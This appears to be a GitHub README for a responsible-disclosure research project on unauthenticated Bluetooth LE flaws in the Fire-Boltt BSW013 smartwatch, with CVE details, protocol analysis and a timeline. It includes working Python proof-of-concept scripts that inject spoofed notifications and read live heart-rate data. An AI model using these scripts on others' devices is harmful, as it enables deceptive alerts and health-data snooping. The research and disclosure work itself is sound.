

# 🔵 Fire-Boltt BSW013 BLE Vulnerability Research

**CVE-2026-109570 · CVE-2026-109571**

[![CVE-2026-109570](https://img.shields.io/badge/CVE--2026--109570-MEDIUM%205.3-orange?style=for-the-badge&logo=shield)](https://www.vulncheck.com/advisories/fire-boltt-bsw013-through-v0-0.8-unauthenticated-ble-notification-injection)
[![CVE-2026-109571](https://img.shields.io/badge/CVE--2026--109571-MEDIUM%204.3-yellow?style=for-the-badge&logo=shield)](https://www.vulncheck.com/advisories/fire-boltt-bsw013-firmware-through-v0-0.8-unauthenticated-heart-rate-disclosure-via-ble)
[![CWE-306](https://img.shields.io/badge/CWE--306-Missing%20Auth-red?style=for-the-badge)](https://cwe.mitre.org/data/definitions/306.html)
[![CISA-ADP](https://img.shields.io/badge/CISA--ADP-Enriched-blue?style=for-the-badge)](https://www.cisa.gov/)
[![Disclosure](https://img.shields.io/badge/Disclosure-Responsible-green?style=for-the-badge)](https://github.com/Pratham-16/fireboltt-Bsw013-BLE-vuln)

> **Researcher:** Pratham A Gowda ([@b14ckW0lf](https://github.com/Pratham-16))  
> **CNA:** VulnCheck · **Published:** 2026-10-12 · **Affected:** Fire-Boltt BSW013 ≤ V0.0.8

</div>

---

## 📋 Summary

Security research on the **Fire-Boltt BSW013** consumer smartwatch revealing **three unauthenticated BLE vulnerabilities** that allow any attacker within Bluetooth range to:

| # | Finding | CVE | CVSS |
|---|---------|-----|------|
| A | Arbitrary notification injection + vibration trigger (zero user interaction) | CVE-2026-109570 | 5.3 MEDIUM |
| B | Plaintext device info disclosure via unauthenticated pairing prompt | — | 4.2 |
| C | Live heart rate data exposure without pairing or bonding | CVE-2026-109571 | 4.3 MEDIUM |

All three findings require **no authentication, no pairing, and no user interaction** (Finding A & C). The watch protocol uses a CRC-16/ARC checksum as its only protection — no encryption, no nonce, no session tokens.

---

## 🔬 Research Methodology

```
Phase 1 → HCI Snoop Logging      : Captured 49,795 real BLE packets from live device
Phase 2 → btsnoop Parsing        : Custom Python parser for HCI packet format
Phase 3 → Protocol Analysis      : Entropy analysis proved no encryption (4.223 bits/byte)
Phase 4 → Command Mapping        : Enumerated 50 unique ATT write signatures
Phase 5 → PoC Development        : Replay → custom crafted packets → CRC reverse engineered
Phase 6 → Responsible Disclosure : Vendor (Fire-Boltt) + CERT-In + VulnCheck CNA
```

**Key technical finding:** CRC-16/ARC (poly `0x8005`, reflected, init `0x0000`) computed over `packet[6:]` — verified against 25/25 real samples. This allowed building fully crafted arbitrary-content packets, not just replay.

---

## 🧪 Proof of Concept

### Finding A — Unauthenticated Notification Injection (CVE-2026-109570)

Craft a BLE write to ATT handle `0x0010` with custom title/body and valid CRC. Watch vibrates and displays attacker-controlled text with **zero user interaction required**.

```python
import asyncio
import struct
from bleak import BleakClient

TARGET_MAC = "XX:XX:XX:XX:XX:XX"  # Fire-Boltt BSW013
CHAR_UUID  = "0000ffd9-0000-1000-8000-00805f9b34fb"

def crc16_arc(data: bytes) -> int:
    crc = 0x0000
    for byte in data:
        crc ^= byte
        for _ in range(8):
            if crc & 1:
                crc = (crc >> 1) ^ 0xA001
            else:
                crc >>= 1
    return crc

def build_notification(title: str, body: str) -> bytes:
    t = title.encode("utf-8")
    b = body.encode("utf-8")
    # Header: AB 01 00 04 <cmd> <key> | payload | CRC
    inner = bytes([0x04, 0x01]) + bytes([len(t)]) + t + bytes([len(b)]) + b
    header = bytes([0xAB, 0x01, 0x00, len(inner)])
    payload = header + inner
    crc = crc16_arc(payload[6:])  # CRC over payload[6:]
    return payload + struct.pack("<H", crc)

async def inject(title, body):
    async with BleakClient(TARGET_MAC) as client:
        pkt = build_notification(title, body)
        await client.write_gatt_char(CHAR_UUID, pkt, response=True)
        print(f"[+] Injected: '{title}' / '{body}'")

asyncio.run(inject("Security Alert", "Your account has been compromised."))
```

### Finding C — Unauthenticated Heart Rate Disclosure (CVE-2026-109571)

```python
import asyncio
from bleak import BleakClient

TARGET_MAC = "XX:XX:XX:XX:XX:XX"
HR_CHAR    = "00002a37-0000-1000-8000-00805f9b34fb"  # Standard Heart Rate Measurement

def hr_callback(sender, data):
    bpm = data[1]
    print(f"[+] Live BPM (no auth): {bpm}")

async def sniff_hr():
    async with BleakClient(TARGET_MAC) as client:
        await client.start_notify(HR_CHAR, hr_callback)
        print("[*] Subscribed — receiving live heart rate (no pairing required)")
        await asyncio.sleep(30)

asyncio.run(sniff_hr())
```

---

## 📡 Protocol Analysis

```
Packet entropy:    4.223 bits/byte  → structured, NOT encrypted
Unique byte vals:  169/256 (66%)    → highly predictable
FD57 cmd entropy:  3.483 bits       → extremely structured / deterministic

Most common bytes: 0x01 (18.52%), 0x04 (15.94%), 0x00 (15.87%)
Auth mechanisms:   NONE (no nonces, no session tokens, no MACs observed)
Checksum:          CRC-16/ARC only  (poly 0x8005 reflected, init 0x0000)
```

**Entropy below 4.5 bits/byte on a 49,795-packet capture confirms the protocol is unencrypted and structurally deterministic** — replay attacks are trivially viable.

---

## 📁 Repository Structure

```
fireboltt-Bsw013-BLE-vuln/
├── poc/
│   ├── notify_inject.py       # Finding A PoC — notification injection
│   ├── hr_sniff.py            # Finding C PoC — heart rate disclosure
│   └── crc16_verify.py        # CRC-16/ARC verification against real samples
├── analysis/
│   ├── better_parser.py       # btsnoop HCI packet parser
│   ├── analyze_commands.py    # ATT command pattern extractor
│   └── entropy_calc.py        # Byte entropy analysis
├── advisory/
│   └── BSW013_security_advisory.md   # Full technical advisory (PDF also available)
└── README.md
```

---

## 🛡️ Disclosure Timeline

| Date | Event |
|------|-------|
| 2026-08-04 | Initial responsible disclosure to Fire-Boltt (`infocare@boltt.com`) |
| 2026-08-05 | CVE request submitted to MITRE CNA-LR (CAN-2026-2035150) |
| 2026-08-xx | Follow-up disclosure email sent (heart rate finding added) |
| 2026-08-xx | CERT-In notified via `vdisclose@cert-in.org.in` — formal acknowledgment received |
| 2026-08-xx | Submission to VulnCheck CNA (`disclosures@vulncheck.com`) |
| 2026-08-xx | VulnCheck analyst (Wade Sparks III) confirmed processing |
| 2026-10-12 | **CVE-2026-109570 published** (VulnCheck CNA) |
| 2026-10-12 | **CVE-2026-109571 published** (VulnCheck CNA) |
| 2026-10-13 | CISA-ADP enrichment applied to CVE-2026-109570 |

---

## 🔗 References

- [CVE-2026-109570 — NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-109570)
- [CVE-2026-109571 — NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-109571)
- [VulnCheck Advisory — Notification Injection](https://www.vulncheck.com/advisories/fire-boltt-bsw013-through-v0-0.8-unauthenticated-ble-notification-injection)
- [VulnCheck Advisory — Heart Rate Disclosure](https://www.vulncheck.com/advisories/fire-boltt-bsw013-firmware-through-v0-0.8-unauthenticated-heart-rate-disclosure-via-ble)

---

## ⚠️ Disclaimer

This research was conducted on a personally owned device for educational and responsible disclosure purposes. All findings were reported to the vendor and relevant authorities before public release. PoC scripts are provided for research and verification only.

---

<div align="center">

**Credited by VulnCheck & CISA-ADP as: Pratham A Gowda**

[![GitHub](https://img.shields.io/badge/GitHub-Pratham--16-181717?style=flat&logo=github)](https://github.com/Pratham-16)
[![TryHackMe](https://img.shields.io/badge/TryHackMe-b14ckW0lf-212C42?style=flat&logo=tryhackme)](https://tryhackme.com/p/b14ckW0lf)

</div>
